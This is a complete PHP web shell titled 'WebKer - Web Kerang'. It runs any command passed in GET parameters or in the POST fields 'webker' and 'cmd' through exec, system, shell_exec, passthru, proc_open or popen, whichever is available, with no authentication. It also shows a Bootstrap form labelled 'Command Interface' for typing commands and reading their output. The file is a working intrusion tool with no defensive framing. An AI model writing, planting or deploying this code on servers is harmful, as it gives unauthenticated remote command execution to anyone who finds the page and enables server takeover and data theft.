<?php

$functions = [
    'exec' => 'exec',
    'system' => 'system',
    'shell_exec' => 'shell_exec',
    'passthru' => 'passthru',
    'proc_open' => 'proc_open',
    'popen' => 'popen'
];

function executeCommand($availableFunctions, $command)
{
    if ($availableFunctions['exec'] && function_exists('exec')) {
        exec($command, $output);
        return implode("\n", $output);
    } elseif ($availableFunctions['system'] && function_exists('system')) {
        ob_start();
        system($command);
        return ob_get_clean();
    } elseif ($availableFunctions['shell_exec'] && function_exists('shell_exec')) {
        return shell_exec($command);
    } elseif ($availableFunctions['passthru'] && function_exists('passthru')) {
        ob_start();
        passthru($command);
        return ob_get_clean();
    } elseif ($availableFunctions['proc_open'] && function_exists('proc_open')) {
        $descriptorspec = [
            0 => ["pipe", "r"],
            1 => ["pipe", "w"],
            2 => ["pipe", "w"]
        ];
        $process = proc_open($command, $descriptorspec, $pipes);
        if (is_resource($process)) {
            fclose($pipes[0]);
            $output = stream_get_contents($pipes[1]);
            fclose($pipes[1]);
            proc_close($process);
            return $output;
        }
    } elseif ($availableFunctions['popen'] && function_exists('popen')) {
        $handle = popen($command, 'r');
        $output = '';
        while (!feof($handle)) {
            $output .= fgets($handle);
        }
        pclose($handle);
        return $output;
    } else {
        return "No available functions to execute the command. Web shell cannot run.";
    }
}

?>

<!DOCTYPE html>
<html lang="en">

<html lang="en">

<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>WebKer - Web Kerang</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.9/dist/css/bootstrap.min.css" rel="stylesheet" integrity="sha384-yEPZ7jP9S0QKiUQ0m3jjsO4ProIW7wvR9gXkI7JOGa2XVsw53Yke2bsdkBbjmmiX" crossorigin="anonymous">
</head>

<body>

    <div class="container mt-5">
        <h2>WebKer - Web Kerang</h2>

        <?php

        // Detect if the request is coming from a method GET
        if (!isset($_POST['execute']) && !empty($_REQUEST) && !empty($_SERVER['QUERY_STRING'])) {

            foreach ($_REQUEST as $key => $value) {
                echo "<pre>";
                echo executeCommand($functions, $_REQUEST[$key]);
                echo "</pre>";
            }

            // Check if the request is coming from a method POST with the 'webker' parameter
        } else if (isset($_POST['webker'])) {

            echo "<pre>";
            echo executeCommand($functions, $_POST['webker']);
            echo "</pre>";

            // Check if the request is coming from a method POST with the 'cmd' parameter
        } else if (isset($_POST['cmd']) && !isset($_POST['execute'])) {
            echo "<pre>";
            echo executeCommand($functions, $_POST['cmd']);
            echo "</pre>";
        } else if (!isset($_POST['execute']) && !isset($_POST['cmd'])) {
            echo "<pre>";
            echo "No command provided. Please provide a command via GET or POST request.";
            echo "</pre>";
        }

        ?>

        <p>Listen for incoming connections and execute commands.</p>
    </div>

    <hr />

    <div class="container mt-5">
        <div class="card shadow-sm">
            <div class="card-header bg-dark text-white">
                Command Interface
            </div>

            <div class="card-body">
                <form method="POST" class="d-flex gap-2">
                    <input
                        type="text"
                        id="cmd"
                        name="cmd"
                        class="form-control"
                        placeholder="Enter command..."
                        autocomplete="off"
                        required>

                    <button type="submit" name="execute" class="btn btn-primary">
                        Execute
                    </button>
                </form>

                <?php if (isset($_POST['cmd'])): ?>
                    <div class="mt-4">
                        <div class="d-flex justify-content-between mb-2">
                            <strong>Output</strong>
                            <small class="text-muted">
                                <?= htmlspecialchars($_POST['cmd']) ?>
                            </small>
                        </div>

                        <div class="bg-dark text-light rounded p-3">
                            <pre class="mb-0"
                                style="font-family: monospace; white-space: pre-wrap; overflow-x: auto;"><?php
                                                                                                            echo htmlspecialchars(
                                                                                                                executeCommand($functions, $_POST['cmd'])
                                                                                                            );
                                                                                                            ?></pre>
                        </div>
                    </div>
                <?php endif; ?>
            </div>
        </div>
    </div>

    <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.9/dist/js/bootstrap.bundle.min.js" integrity="sha384-WyOxWvTyr1QaMPfiPJSv76iReVthorl5uWlFtZPyK0IEB0hGzo9y5Bp9mYanr8Bu" crossorigin="anonymous"></script>
</body>

</html>